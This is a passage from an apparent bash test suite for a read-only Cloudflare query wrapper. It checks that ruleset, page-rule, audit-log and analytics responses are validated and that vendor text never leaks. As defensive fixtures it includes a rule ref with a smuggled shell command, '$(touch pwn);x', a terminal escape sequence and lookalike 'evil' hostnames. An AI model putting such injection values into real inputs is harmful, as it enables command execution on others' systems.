    '{success:true,result:{id:$id,version:$ver,last_updated:$lu,rules:[{ref:$ref,enabled:true,action_parameters:{ssl:$ssl},expression:"x"}]}}'
}
ENTRY_VALID_ARGS=('"e1"' '"1"' '"2026-10-01T12:00:00Z"' '"r1"' '"flexible"')
# entry_with <index 0-4> <json literal>: the valid entry body with one field replaced
entry_with() {
  local -a a=("${ENTRY_VALID_ARGS[@]}")
  a[$1]="$2"
  entry_body "${a[@]}"
}
page_body() { # id status ssl pattern : each a JSON literal
  jqm -nc --argjson id "$1" --argjson st "$2" --argjson ssl "$3" --argjson pat "$4" \
    '{success:true,result:[{id:$id,status:$st,targets:[{target:"url",constraint:{operator:"matches",value:$pat}}],actions:[{id:"ssl",value:$ssl}]}]}'
}
# grp_proj runs its parts in the order of the rows; each part is a set of wrapper runs that needs nothing from another part.
PROJ_PARTS=(basic records fields analytics message charset apierror colo cap coloerr)
grp_proj() {
  local p
  for p in "${PROJ_PARTS[@]}"; do if part proj "$p"; then "grp_proj_$p"; fi; done
}
grp_proj_basic() {
  # ssl-mode
  pr ssl-mode "$SSL_OK"
  t "proj[ssl-mode]: id/value/modified_on projected" jqe '.subcommand=="ssl-mode" and .id=="ssl" and .value=="strict" and .modified_on=="2026-10-01T12:00:00.000000Z"'
  pr ssl-mode '{"success":true,"result":{"id":"ssl","value":"weird","modified_on":"2026-10-01T12:00:00Z"}}'
  t "proj[ssl-mode]: an unknown value prints as other" jqe '.value=="other"'
  pr ssl-mode "$(jqm -nc '{success:true,result:{id:"ssl",value:"strict\nevil",modified_on:"2026-10-01T12:00:00Z"}}')"
  t "proj[ssl-mode]: a value with an embedded newline prints as other (anchored regex)" jqe '.value=="other"'
  pr ssl-mode '{"success":true,"result":{"value":"full"}}'
  t "proj[ssl-mode]: a missing result.id prints as invalid" jqe '.value=="full" and .id=="invalid"'
  pr ssl-mode '{"success":true,"errors":[]}'
  t "proj[ssl-mode]: a body without result is bad-response (shape), not a jq failure" eq "$L1" "cloudflare-readonly: ssl-mode unverified - bad-response (shape)"

  # config-entrypoint
  pr config-entrypoint "$ENTRY_OK"
  t "proj[config-entrypoint]: ok" eq "$L1" "cloudflare-readonly: config-entrypoint ok"
  t "proj[config-entrypoint]: header fields, rule_count 3, enabled_ssl_rules 2" jqe '.id=="entryid123" and .version=="7" and .last_updated=="2026-10-01T12:00:00.000000Z" and .rule_count==3 and .enabled_ssl_rules==2'
  t "proj[config-entrypoint]: rules in entrypoint order" jqe '[.rules[].ref]==["aaa111","dcb85b75bc3c4f4aa2a8c13a080bf854","ccc333"]'
  t "proj[config-entrypoint]: adopted rule enabled, ssl flexible, both hosts true" jqe '.rules[1].enabled==true and .rules[1].ssl=="flexible" and .rules[1].mentions_app_host==true and .rules[1].mentions_lb_staging_host==true'
  t "proj[config-entrypoint]: app.soleur.ai.evil does not set mentions_app_host" jqe '.rules[2].mentions_app_host==false and .rules[2].mentions_lb_staging_host==false'
  t "proj[config-entrypoint]: disabled rule keeps enabled false" jqe '.rules[0].enabled==false and .rules[0].ssl=="strict"'
  t "proj[config-entrypoint]: only the allowed keys at the top" jqe '(keys|sort)==["enabled_ssl_rules","id","last_updated","rule_count","rules","subcommand","version"]'
  t "proj[config-entrypoint]: only the allowed keys per rule" jqe 'all(.rules[]; (keys|sort)==["enabled","host_literal_only","mentions_app_host","mentions_lb_staging_host","ref","ssl"])'
  t "proj[config-entrypoint]: an expression with trailing text is not host_literal_only" jqe '[.rules[].host_literal_only]==[false,false,true]'
  t "proj[config-entrypoint]: no expression or description text in any output" leak_scan "$WORK/comb.txt"
  pr config-entrypoint '{"success":true,"result":{"id":"e1","rules":[]}}'
  t "proj[config-entrypoint]: version absent prints null, empty rules count 0, enabled_ssl_rules 0" jqe '.version==null and .rule_count==0 and .enabled_ssl_rules==0 and .rules==[]'
  pr config-entrypoint '{"success":true,"result":{"id":"e1","last_updated":"2026-10-01T12:00:00Z"}}'
  t "proj[config-entrypoint]: rules omitted -> rule_count 0 and ok" jqe '.rule_count==0'
  pr config-entrypoint '{"success":true,"result":{"id":"e1","rules":[{"ref":"$(touch pwn);x","enabled":true,"action_parameters":{"ssl":"evil\u001b[31m"},"expression":"x"}]}}'
  t "proj[config-entrypoint]: a ref with shell metacharacters prints as invalid" jqe '.rules[0].ref=="invalid"'
  t "proj[config-entrypoint]: an unknown ssl value prints as other" jqe '.rules[0].ssl=="other"'
  pr config-entrypoint '{"success":true,"result":{"id":"e1","rules":"nope"}}'
  t "proj[config-entrypoint]: rules of the wrong type is bad-response" contains "$L1" "unverified - bad-response"

  # pagerules-ssl
  pr pagerules-ssl "$PAGE_OK"
  t "proj[pagerules-ssl]: counts" jqe '.active_rule_count==2 and .ssl_rule_count==1 and (.ssl_rules|length)==1'
  t "proj[pagerules-ssl]: ssl rule projected, matches_app_host true" jqe '.ssl_rules[0]=={id:"pr1",status:"active",target_count:1,ssl:"flexible",matches_app_host:true}'
  t "proj[pagerules-ssl]: URL patterns never printed" leak_scan "$WORK/comb.txt"
  pr pagerules-ssl '{"success":true,"result":[]}'
  t "proj[pagerules-ssl]: an empty list is ok with zero counts" jqe '.active_rule_count==0 and .ssl_rule_count==0 and .ssl_rules==[]'

  # change-history
  pr change-history "$(audit_body 3)"
  t "proj[change-history]: counts by action and resource type" jqe '.rows==3 and .by_action_type=={"token_create":2,"zone.ruleset_update":1} and .by_resource_type=={"token":3}'
  t "proj[change-history]: oldest/newest from action.time, not truncated" jqe '.oldest_time=="2026-11-01T10:00:00Z" and .newest_time=="2026-11-03T10:00:00Z" and .truncated==false'
  t "proj[change-history]: no actor, IP or raw row" leak_scan "$WORK/comb.txt"
  pr change-history "$(audit_body 50)"
  t "proj[change-history]: 50 rows -> truncated true" jqe '.rows==50 and .truncated==true'
  pr change-history "$(jqm -nc '{success:true,result:[{action:{type:"Bad Type!",time:"yesterday"},resource:{type:"x y"}}]}')"
  t "proj[change-history]: group keys and times are checked (invalid)" jqe '.by_action_type=={"invalid":1} and .by_resource_type=={"invalid":1} and .oldest_time==null'
  pr change-history '{"success":true,"result":[]}'
  t "proj[change-history]: no rows is ok with rows 0" jqe '.rows==0 and .truncated==false'
}
grp_proj_records() {
  # --- Records inputs (W2): the verdict rests on counts, not on the literal-substring host booleans ---
  local ADOPTED='{"ref":"dcb85b75bc3c4f4aa2a8c13a080bf854","enabled":true,"action_parameters":{"ssl":"flexible"},"expression":"(http.host in {\"app.soleur.ai\" \"lb-staging.soleur.ai\"})"}'
  entry_rules() { printf '{"success":true,"result":{"id":"e1","rules":[%s]}}' "$1"; }
  pr config-entrypoint "$(entry_rules "$ADOPTED")"
  t "records[B]: the adopted rule alone -> enabled_ssl_rules 1, rule_count 1" jqe '.enabled_ssl_rules==1 and .rule_count==1'
  pr config-entrypoint "$(entry_rules "$ADOPTED"',{"ref":"wild1","enabled":true,"action_parameters":{"ssl":"off"},"expression":"ends_with(http.host, \".soleur.ai\") EXPR_CANARY_W"}')"
  t "records[B]: a wildcard ends_with SSL override -> enabled_ssl_rules 2 although it names neither host" jqe '.enabled_ssl_rules==2 and .rules[1].ssl=="off" and .rules[1].mentions_app_host==false and .rules[1].mentions_lb_staging_host==false'
  t "records[B]: the wildcard rule's expression text is never printed" leak_scan "$WORK/comb.txt"
  pr config-entrypoint "$(entry_rules "$ADOPTED"',{"ref":"wild2","enabled":true,"action_parameters":{"ssl":"off"},"expression":"true"}')"
  t "records[B]: an expression of literally true with ssl off -> enabled_ssl_rules 2" jqe '.enabled_ssl_rules==2 and .rules[1].mentions_app_host==false'
  pr config-entrypoint "$(entry_rules "$ADOPTED"',{"ref":"noenabled","action_parameters":{"ssl":"full"},"expression":"(http.host eq \"x.example\")"}')"
  t "records[B]: a rule that omits enabled counts as enabled (!= false) -> enabled_ssl_rules 2, enabled true" jqe '.enabled_ssl_rules==2 and .rules[1].enabled==true'
  pr config-entrypoint "$(entry_rules "$ADOPTED"',{"ref":"offrule","enabled":false,"action_parameters":{"ssl":"off"},"expression":"true"}')"
  t "records[B]: a disabled ssl rule is not counted -> enabled_ssl_rules 1, enabled false" jqe '.enabled_ssl_rules==1 and .rules[1].enabled==false'
  pr config-entrypoint "$(entry_rules "$ADOPTED"',{"ref":"nossl","enabled":true,"action_parameters":{"cache":true},"expression":"true"}')"
  t "records[B]: an enabled rule with no ssl is not counted -> enabled_ssl_rules 1" jqe '.enabled_ssl_rules==1 and .rules[1].ssl==null'
  pr config-entrypoint "$(entry_rules "$ADOPTED"',{"ref":"near","enabled":true,"action_parameters":{"ssl":"off"},"expression":"(http.host eq \"lb-staging.soleur.ai.evil\")"}')"
  t "records[B]: a lb-staging.soleur.ai.evil near-miss does not set the host figure but still counts as an ssl rule" jqe '.enabled_ssl_rules==2 and .rules[1].mentions_lb_staging_host==false and .rules[1].mentions_app_host==false'
  # host_literal_only (#12742, CTO rulings R1/R2): true ONLY for a whole expression of exactly `(http.host eq "<h>")` or
  # `(http.host in {"<h1>" "<h2>" ...})`, each host 1 to 253 of a-z 0-9 . - (anchored \A and \z). The three live seo-config-rules.tf
  # expressions are the positive rows; every negative is one byte-level way to narrow or widen the match.
  local H253 H254
  H253=$(printf 'a%.0s' $(seq 253)); H254="${H253}a"
  hl_body() { jqm -nc '{success:true,result:{id:"e1",rules:[$ARGS.positional[] | {ref:"hl",enabled:true,action_parameters:{ssl:"strict"},expression:.}]}}' --args "$@"; }
  pr config-entrypoint "$(hl_body '(http.host eq "app.soleur.ai")' '(http.host in {"soleur.ai" "www.soleur.ai"})' '(http.host in {"app.soleur.ai" "lb-staging.soleur.ai"})' "(http.host eq \"$H253\")")"
  t "host_literal[B]: the live eq and in-set expressions and a 253-character host are host_literal_only" jqe '[.rules[].host_literal_only]==[true,true,true,true] and [.rules[].mentions_app_host]==[true,false,true,false]'
  pr config-entrypoint "$(hl_body 'not (http.host eq "app.soleur.ai") EXPR_CANARY_H1' '(http.host eq "app.soleur.ai") and true' '(http.host eq "app.soleur.ai" and starts_with(http.request.uri.path, "/x"))' '(http.host eq "a" or http.host eq "b")' 'true' '(http.host in {})' '(http.host  eq "app.soleur.ai")' '(http.host eq "a\" or true or \"b")')"
  t "host_literal[B]: a negation, a trailing clause, a path clause, an or, true, an empty set, a double space or a quote break is not host_literal_only" jqe '[.rules[].host_literal_only]==[false,false,false,false,false,false,false,false] and .rules[0].mentions_app_host==true'
  t "host_literal[B]: no expression text is printed" leak_scan "$WORK/comb.txt"
  pr config-entrypoint "$(hl_body $'(http.host eq "app.soleur.ai")\n')"
  t "host_literal[B]: a trailing newline is not host_literal_only (\\z, not \$)" jqe '.rules[0].host_literal_only==false'
  pr config-entrypoint "$(hl_body ' (http.host eq "app.soleur.ai")')"
  t "host_literal[B]: a leading space is not host_literal_only (\\A anchor)" jqe '.rules[0].host_literal_only==false'
  pr config-entrypoint "$(hl_body '(http.host eq "APP.soleur.ai")' "(http.host eq \"$H254\")")"
  t "host_literal[B]: an uppercase host or a 254-character host is not host_literal_only" jqe '[.rules[].host_literal_only]==[false,false]'
  pr config-entrypoint '{"success":true,"result":{"id":"e1","rules":[{"ref":"n1","enabled":true,"action_parameters":{"ssl":"strict"}},{"ref":"n2","enabled":true,"action_parameters":{"ssl":"strict"},"expression":7}]}}'
  t "host_literal[B]: a missing or non-string expression is not host_literal_only" jqe '[.rules[].host_literal_only]==[false,false]'
  pr config-entrypoint "$(hl_body '(http.host ne "app.soleur.ai")' '(http.host contains "app.soleur.ai")' '(http.host matches "app.soleur.ai")' '(http.host wildcard "app.soleur.ai")')"
  t "host_literal[B]: an ne, contains, matches or wildcard operator is not host_literal_only (eq and in only)" jqe '[.rules[].host_literal_only]==[false,false,false,false]'
  pr config-entrypoint "$(hl_body '(http.referer eq "app.soleur.ai")' '(http.request.uri.path eq "app.soleur.ai")')"
  t "host_literal[B]: an http.referer or http.request.uri.path field is not host_literal_only (http.host only)" jqe '[.rules[].host_literal_only]==[false,false]'
  pr config-entrypoint "$(hl_body '(http.host eq "*.soleur.ai")' '(http.host in {"app.soleur.ai" "*.soleur.ai"})')"
  t "host_literal[B]: a * inside an eq or in-set host is not host_literal_only" jqe '[.rules[].host_literal_only]==[false,false]'
  pr pagerules-ssl "$(page_body '"w1"' '"active"' '"off"' '"*soleur.ai/*"')"
  t "records[C]: a wildcard *soleur.ai/* SSL page rule -> ssl_rule_count 1 although matches_app_host is false" jqe '.ssl_rule_count==1 and .ssl_rules[0].matches_app_host==false and .ssl_rules[0].ssl=="off"'
  t "records[C]: the wildcard pattern text is never printed" leak_scan "$WORK/comb.txt"
  pr pagerules-ssl '{"success":true,"result":[{"id":"two1","status":"active","targets":[{"target":"url","constraint":{"operator":"matches","value":"*other.example/*"}},{"target":"url","constraint":{"operator":"matches","value":"*app.soleur.ai/*"}}],"actions":[{"id":"ssl","value":"full"}]}]}'
  t "records[C]: a two-target rule where only the SECOND matches -> any(), matches_app_host true, target_count 2" jqe '.ssl_rules[0].matches_app_host==true and .ssl_rules[0].target_count==2'
  pr pagerules-ssl '{"success":true,"result":[{"id":"two2","status":"active","targets":[{"target":"url","constraint":{"operator":"matches","value":"*app.soleur.ai/*"}},{"target":"url","constraint":{"operator":"matches","value":"*other.example/*"}}],"actions":[{"id":"ssl","value":"full"}]}]}'
  t "records[C]: a two-target rule where only the FIRST matches -> any(), matches_app_host true" jqe '.ssl_rules[0].matches_app_host==true and .ssl_rules[0].target_count==2'
  pr pagerules-ssl '{"success":true,"result":[{"id":"two3","status":"active","targets":[{"target":"url","constraint":{"operator":"matches","value":"*lb-staging.soleur.ai.evil/*"}},{"target":"url","constraint":{"operator":"matches","value":"*other.example/*"}}],"actions":[{"id":"ssl","value":"off"}]}]}'
  t "records[C]: a lb-staging.soleur.ai.evil near-miss target is an ssl rule (count 1), host figure false" jqe '.ssl_rule_count==1 and .ssl_rules[0].matches_app_host==false'
}
grp_proj_fields() {
  # --- timestamps: Z-suffixed RFC 3339 only, so string min/max ordering is sound ---
  pr change-history '{"success":true,"result":[{"action":{"type":"a","time":"2026-11-01T10:00:00Z"},"resource":{"type":"t"}},{"action":{"type":"a","time":"2026-11-01T10:00:00.5Z"},"resource":{"type":"t"}},{"action":{"type":"a","time":"2026-11-01T09:59:59.999Z"},"resource":{"type":"t"}}]}'
  t "proj[change-history]: newest_time orders a fractional second after the whole second (fraction-aware key)" jqe '.newest_time=="2026-11-01T10:00:00.5Z" and .oldest_time=="2026-11-01T09:59:59.999Z"'
  pr change-history '{"success":true,"result":[{"action":{"type":"a","time":"2026-11-01T10:00:00+01:00"},"resource":{"type":"t"}}]}'
  t "proj[change-history]: an offset-form time is not a Z timestamp and is excluded" jqe '.oldest_time==null and .newest_time==null'
  pr ssl-mode '{"success":true,"result":{"id":"ssl","value":"strict","modified_on":"2026-10-01T12:00:00+01:00"}}'
  t "proj[ssl-mode]: an offset-form modified_on prints invalid" jqe '.modified_on=="invalid"'

  # --- hostile canary-bearing values in EACH projected field ---
  hostile ssl-mode id '{"success":true,"result":{"id":"DESC_CANARY id!","value":"strict","modified_on":"2026-10-01T12:00:00Z"}}' '.id=="invalid" and .value=="strict"'
  hostile ssl-mode value '{"success":true,"result":{"id":"ssl","value":"PATTERN_CANARY","modified_on":"2026-10-01T12:00:00Z"}}' '.value=="other"'
  hostile ssl-mode modified_on '{"success":true,"result":{"id":"ssl","value":"strict","modified_on":"EXPR_CANARY_ts"}}' '.modified_on=="invalid"'
  hostile config-entrypoint entry-id "$(entry_with 0 '"DESC_CANARY id"')" '.id=="invalid" and .version=="1"'
  hostile config-entrypoint version "$(entry_with 1 '"EXPR_CANARY_v"')" '.version=="invalid"'
  hostile config-entrypoint version-too-long "$(entry_with 1 '12345678901')" '.version=="invalid"'
  hostile config-entrypoint last_updated "$(entry_with 2 '"EXPR_CANARY_lu"')" '.last_updated=="invalid"'
  hostile config-entrypoint rule-ref "$(entry_with 3 '"PATTERN_CANARY ref"')" '.rules[0].ref=="invalid"'
  hostile config-entrypoint rule-ssl "$(entry_with 4 '"PATTERN_CANARY"')" '.rules[0].ssl=="other"'
  pr config-entrypoint "$(entry_with 1 '7')"
  t "proj[config-entrypoint]: a numeric version prints as its decimal string" jqe '.version=="7"'
  hostile pagerules-ssl rule-id "$(page_body '"PATTERN_CANARY id"' '"active"' '"flexible"' '"x"')" '.ssl_rules[0].id=="invalid"'
  hostile pagerules-ssl status "$(page_body '"p1"' '"PATTERN_CANARY"' '"flexible"' '"x"')" '.ssl_rules[0].status=="other"'
  hostile pagerules-ssl ssl "$(page_body '"p1"' '"active"' '"PATTERN_CANARY"' '"x"')" '.ssl_rules[0].ssl=="other"'
  hostile change-history action-type '{"success":true,"result":[{"action":{"type":"ACTOR_CANARY","time":"2026-11-01T10:00:00Z"},"resource":{"type":"token"}}]}' '.by_action_type=={"invalid":1} and .by_resource_type=={"token":1}'
  hostile change-history resource-type '{"success":true,"result":[{"action":{"type":"token_create","time":"2026-11-01T10:00:00Z"},"resource":{"type":"EXPR_CANARY_rt"}}]}' '.by_resource_type=={"invalid":1} and .by_action_type=={"token_create":1}'
  hostile change-history action-time '{"success":true,"result":[{"action":{"type":"a","time":"EXPR_CANARY_t"},"resource":{"type":"t"}}]}' '.oldest_time==null and .newest_time==null'
}

# --- analytics projections (HTTP 200 GraphQL bodies; every vendor value is type- and range-checked) ---
AN_NOTE_HEALTH="count is a sampled estimate (adaptive sampling); durations are origin response time for /health, not host- or requestSource-scoped"
AN_NOTE_EDGE="counts are sampled estimates (adaptive sampling); edge-generated blank 502/503/504 pages may be under-reported by this dataset"
# shape_bad <subcommand> <label> <body>: the run is bad-response (shape), exit 14, and nothing from the body is echoed
shape_bad() {
  pr "$1" "$3"
  t "proj[$1]: $2 -> bad-response (shape), exit 14" eq "$L1|$RC" "cloudflare-readonly: $1 unverified - bad-response (shape)|14"
  t "proj[$1]: $2 -> no canary or token in the output" leak_scan "$WORK/comb.txt"
}
# gql_err_body <message> : a 200 body whose first error carries <message>, with canaries in every other field
gql_err_body() {
  jqm -nc --arg m "$1" '{data:null,errors:[{message:$m,path:["viewer","EXPR_CANARY_path"],extensions:{code:"DESC_CANARY_ext"}},{message:"ACTOR_CANARY second message"}],extra:"PATTERN_CANARY_x"}'
}
# err_line <label> <message> <want> : <want> is the exact text after "unverified - " on the first line
err_line() {
  pr analytics-health "$(gql_err_body "$2")"
  t "proj[analytics-health]: api-error message $1" eq "$L1|$RC" "cloudflare-readonly: analytics-health unverified - $3|14"
  t "proj[analytics-health]: api-error message $1 -> no canary, second message or token in the output" leak_scan "$WORK/comb.txt"
}
# rows_of <n> <row> : a JSON array of n copies of one compact row (the text jq prints for it); the row holds no %
rows_of() {
  local many
  printf -v many ",$2%.0s" $(seq "$1")
  printf '[%s]' "${many#,}"
}
grp_proj_analytics() {
  local g1000 g999
  # ---- analytics-health ----
  pr analytics-health "$(gql_wrap "$HEALTH_OK_GROUPS")"
  t "proj[analytics-health]: ok" eq "$L1|$RC" "cloudflare-readonly: analytics-health ok|0"
  t "proj[analytics-health]: an ok run writes nothing to stderr" eq "$ERR" ""
  t "proj[analytics-health]: an ok run echoes no vendor field outside the projection (canaries in unprojected positions)" leak_scan "$WORK/comb.txt"
  t "proj[analytics-health]: only the allowed keys at the top (no truncated, no vendor text)" jqe '(keys|sort)==["note","rows","series","subcommand","window_hours"]'
  t "proj[analytics-health]: subcommand, window_hours and rows" jqe '.subcommand=="analytics-health" and .window_hours==24 and .rows==3'
  t "proj[analytics-health]: only the allowed keys per series row" jqe 'all(.series[]; (keys|sort)==["avg_ms","count","hour","p50_ms","p90_ms"])'
  t "proj[analytics-health]: durations are rounded to one decimal" jqe '.series[0]=={hour:"2026-11-01T10:00:00Z",count:120,avg_ms:332.5,p50_ms:300,p90_ms:478}'
  t "proj[analytics-health]: a JSON null duration passes through as null" jqe '.series[1].avg_ms==null and .series[1].p50_ms==null and .series[1].p90_ms==null and .series[1].count==80'
  t "proj[analytics-health]: a zero duration is kept as 0, not null" jqe '.series[2].avg_ms==0 and .series[2].p90_ms==855'
  t "proj[analytics-health]: the series keeps the ascending hour order" jqe '[.series[].hour]==["2026-11-01T10:00:00Z","2026-11-01T11:00:00Z","2026-11-01T12:00:00Z"]'
  t "proj[analytics-health]: the fixed note is present verbatim" jqe --arg n "$AN_NOTE_HEALTH" '.note==$n'
  pr analytics-health "$(gql_wrap '[]')"
  t "proj[analytics-health]: an empty window is ok with rows 0" jqe '.rows==0 and .series==[]'
  pr analytics-health '{"data":{"viewer":{"zones":[{"httpRequestsAdaptiveGroups":[{"count":1,"dimensions":{"datetimeHour":"2026-11-01T10:00:00Z"},"avg":{"originResponseDurationMs":1},"quantiles":{"originResponseDurationMsP50":1,"originResponseDurationMsP90":1}}]}]}},"errors":[]}'
  t "proj[analytics-health]: an empty errors array with data is ok" eq "$L1" "cloudflare-readonly: analytics-health ok"
  # hostile or out-of-range values: bad-response (shape), never a counter, never a partial row
  local row='{"count":5,"dimensions":{"datetimeHour":"2026-11-01T10:00:00Z"},"avg":{"originResponseDurationMs":1},"quantiles":{"originResponseDurationMsP50":1,"originResponseDurationMsP90":2}}'
  shape_bad analytics-health "a string count" "$(gql_wrap "[$(jqm_in "$row" -c '.count="5"')]")"
  shape_bad analytics-health "a negative count" "$(gql_wrap "[$(jqm_in "$row" -c '.count=-1')]")"
  shape_bad analytics-health "a fractional count" "$(gql_wrap "[$(jqm_in "$row" -c '.count=1.5')]")"
  shape_bad analytics-health "a count above 1e12" "$(gql_wrap "[$(jqm_in "$row" -c '.count=10000000000000')]")"
  shape_bad analytics-health "a null count" "$(gql_wrap "[$(jqm_in "$row" -c '.count=null')]")"
  shape_bad analytics-health "a hostile hour (EXPR_CANARY)" "$(gql_wrap "[$(jqm_in "$row" -c '.dimensions.datetimeHour="EXPR_CANARY_hour"')]")"
  shape_bad analytics-health "an offset-form hour" "$(gql_wrap "[$(jqm_in "$row" -c '.dimensions.datetimeHour="2026-11-01T10:00:00+01:00"')]")"
  shape_bad analytics-health "a numeric hour" "$(gql_wrap "[$(jqm_in "$row" -c '.dimensions.datetimeHour=5')]")"
  shape_bad analytics-health "a missing hour" "$(gql_wrap "[$(jqm_in "$row" -c 'del(.dimensions.datetimeHour)')]")"
  shape_bad analytics-health "a string avg" "$(gql_wrap "[$(jqm_in "$row" -c '.avg.originResponseDurationMs="DESC_CANARY_avg"')]")"
  shape_bad analytics-health "a negative p50" "$(gql_wrap "[$(jqm_in "$row" -c '.quantiles.originResponseDurationMsP50=-1')]")"
  shape_bad analytics-health "a p90 above 1e7" "$(gql_wrap "[$(jqm_in "$row" -c '.quantiles.originResponseDurationMsP90=20000000')]")"
  shape_bad analytics-health "a missing avg object" "$(gql_wrap "[$(jqm_in "$row" -c 'del(.avg)')]")"
  shape_bad analytics-health "a missing quantiles object" "$(gql_wrap "[$(jqm_in "$row" -c 'del(.quantiles)')]")"
  shape_bad analytics-health "a group that is not an object" "$(gql_wrap '[5]')"
  shape_bad analytics-health "groups that are not an array" "$(gql_wrap '{"a":1}')"
  shape_bad analytics-health "data null with no errors" '{"data":null,"errors":null}'
  shape_bad analytics-health "a body with no data at all" '{"errors":null}'
  shape_bad analytics-health "two zones" '{"data":{"viewer":{"zones":[{"httpRequestsAdaptiveGroups":[]},{"httpRequestsAdaptiveGroups":[]}]}},"errors":null}'
  shape_bad analytics-health "a zone with no groups field" '{"data":{"viewer":{"zones":[{}]}},"errors":null}'
  shape_bad analytics-health "zones that is not an array" '{"data":{"viewer":{"zones":{}}},"errors":null}'
  shape_bad analytics-health "errors that is a string" '{"data":null,"errors":"EXPR_CANARY_errs"}'
  shape_bad analytics-health "valid groups beside errors that is a string" "$(jqm_in "$(gql_wrap "$HEALTH_OK_GROUPS")" -c '.errors="EXPR_CANARY_errs2"')"
  pr analytics-health "$(jqm_in "$(gql_wrap "$HEALTH_OK_GROUPS")" -c '.errors=[{message:"partial failure"}]')"
  t "proj[analytics-health]: valid groups beside a non-empty errors array is an api-error (errors win over data)" eq "$L1|$RC" "cloudflare-readonly: analytics-health unverified - api-error (graphql: partial failure)|14"
  pr analytics-health '{"data":{"viewer":{"zones":[]}},"errors":null}'
  t "proj[analytics-health]: zones [] with no errors -> unverified - no-zone-access, exit 14 (not 11)" eq "$L1|$RC" "cloudflare-readonly: analytics-health unverified - no-zone-access|14"
  pr analytics-edge-errors '{"data":{"viewer":{"zones":[]}},"errors":null}'
  t "proj[analytics-edge-errors]: zones [] with no errors -> unverified - no-zone-access, exit 14 (not 11)" eq "$L1|$RC" "cloudflare-readonly: analytics-edge-errors unverified - no-zone-access|14"

  # ---- analytics-edge-errors ----
  pr analytics-edge-errors "$(gql_wrap "$EDGE_OK_GROUPS")"
  t "proj[analytics-edge-errors]: ok" eq "$L1|$RC" "cloudflare-readonly: analytics-edge-errors ok|0"
  t "proj[analytics-edge-errors]: an ok run writes nothing to stderr" eq "$ERR" ""
  t "proj[analytics-edge-errors]: an ok run echoes no vendor field outside the projection (canaries in unprojected positions)" leak_scan "$WORK/comb.txt"
  t "proj[analytics-edge-errors]: only the allowed keys at the top" jqe '(keys|sort)==["by_status","hourly","note","rows","subcommand","truncated","window_hours"]'
  t "proj[analytics-edge-errors]: rows, window_hours and truncated false below the limit" jqe '.subcommand=="analytics-edge-errors" and .window_hours==24 and .rows==4 and .truncated==false'
  t "proj[analytics-edge-errors]: by_status sums the counts per observed status, keyed as strings" jqe '.by_status=={"502":7,"503":3,"520":4}'
  t "proj[analytics-edge-errors]: hourly is sorted ascending by hour then status" jqe '[.hourly[]|[.hour,.status,.count]]==[["2026-11-01T10:00:00Z",502,5],["2026-11-01T11:00:00Z",502,2],["2026-11-01T11:00:00Z",503,3],["2026-11-01T12:00:00Z",520,4]]'
  t "proj[analytics-edge-errors]: the fixed note is present verbatim" jqe --arg n "$AN_NOTE_EDGE" '.note==$n'
  # input order is deliberately neither hour-ascending nor status-ascending: a sort on the hour alone, or status first, gives another list
  pr analytics-edge-errors "$(gql_wrap '[{"count":3,"dimensions":{"datetimeHour":"2026-11-01T11:00:00Z","edgeResponseStatus":503}},{"count":2,"dimensions":{"datetimeHour":"2026-11-01T11:00:00Z","edgeResponseStatus":502}},{"count":1,"dimensions":{"datetimeHour":"2026-11-01T10:00:00Z","edgeResponseStatus":520}}]')"
  t "proj[analytics-edge-errors]: hourly sorts by hour first, then status, whatever the input order" jqe '[.hourly[]|[.hour,.status,.count]]==[["2026-11-01T10:00:00Z",520,1],["2026-11-01T11:00:00Z",502,2],["2026-11-01T11:00:00Z",503,3]]'
  pr analytics-edge-errors "$(gql_wrap '[]')"
  t "proj[analytics-edge-errors]: an empty window is ok with no statuses" jqe '.rows==0 and .by_status=={} and .hourly==[] and .truncated==false'
  pr analytics-edge-errors "$(gql_wrap '[{"count":1,"dimensions":{"datetimeHour":"2026-11-01T10:00:00Z","edgeResponseStatus":500}},{"count":2,"dimensions":{"datetimeHour":"2026-11-01T10:00:00Z","edgeResponseStatus":599}}]')"
  t "proj[analytics-edge-errors]: statuses 500 and 599 are inside the 500..599 bound" jqe '.by_status=={"500":1,"599":2}'
  g1000=$(rows_of 1000 '{"count":1,"dimensions":{"datetimeHour":"2026-11-01T10:00:00Z","edgeResponseStatus":502}}')
  g999=$(rows_of 999 '{"count":1,"dimensions":{"datetimeHour":"2026-11-01T10:00:00Z","edgeResponseStatus":502}}')
  pr analytics-edge-errors "$(gql_wrap "$g1000")"
  t "proj[analytics-edge-errors]: 1000 rows -> truncated true" jqe '.rows==1000 and .truncated==true and .by_status=={"502":1000}'
  pr analytics-edge-errors "$(gql_wrap "$g999")"
  t "proj[analytics-edge-errors]: 999 rows -> truncated false" jqe '.rows==999 and .truncated==false'
  local erow='{"count":5,"dimensions":{"datetimeHour":"2026-11-01T10:00:00Z","edgeResponseStatus":502}}'
  shape_bad analytics-edge-errors "a 404 status (outside 500..599)" "$(gql_wrap "[$(jqm_in "$erow" -c '.dimensions.edgeResponseStatus=404')]")"
  shape_bad analytics-edge-errors "a 499 status" "$(gql_wrap "[$(jqm_in "$erow" -c '.dimensions.edgeResponseStatus=499')]")"
  shape_bad analytics-edge-errors "a 600 status" "$(gql_wrap "[$(jqm_in "$erow" -c '.dimensions.edgeResponseStatus=600')]")"
  shape_bad analytics-edge-errors "a string status" "$(gql_wrap "[$(jqm_in "$erow" -c '.dimensions.edgeResponseStatus="502"')]")"
  shape_bad analytics-edge-errors "a fractional status" "$(gql_wrap "[$(jqm_in "$erow" -c '.dimensions.edgeResponseStatus=502.5')]")"
  shape_bad analytics-edge-errors "a missing status" "$(gql_wrap "[$(jqm_in "$erow" -c 'del(.dimensions.edgeResponseStatus)')]")"
  shape_bad analytics-edge-errors "a negative count" "$(gql_wrap "[$(jqm_in "$erow" -c '.count=-3')]")"
  shape_bad analytics-edge-errors "a hostile hour" "$(gql_wrap "[$(jqm_in "$erow" -c '.dimensions.datetimeHour="PATTERN_CANARY_h"')]")"
  shape_bad analytics-edge-errors "data null with no errors" '{"data":null}'
  shape_bad analytics-edge-errors "two zones" '{"data":{"viewer":{"zones":[{"httpRequestsAdaptiveGroups":[]},{"httpRequestsAdaptiveGroups":[]}]}},"errors":null}'

}
grp_proj_message() {
  # ---- the bounded vendor message on an api-error (the one stated exception to the value-free rule) ----
  err_line "a plain allowed-punctuation message is printed" 'Cannot query field "xyz" on type '"'"'Zone'"'"' (a.b-c_1)' 'api-error (graphql: Cannot query field "xyz" on type '"'"'Zone'"'"' (a.b-c_1))'
  err_line "of exactly 160 characters is printed" "$(printf 'a %.0s' $(seq 1 80))" "api-error (graphql: $(printf 'a %.0s' $(seq 1 80)))"
  err_line "of 161 characters is omitted" "$(printf 'a %.0s' $(seq 1 80))a" "api-error"
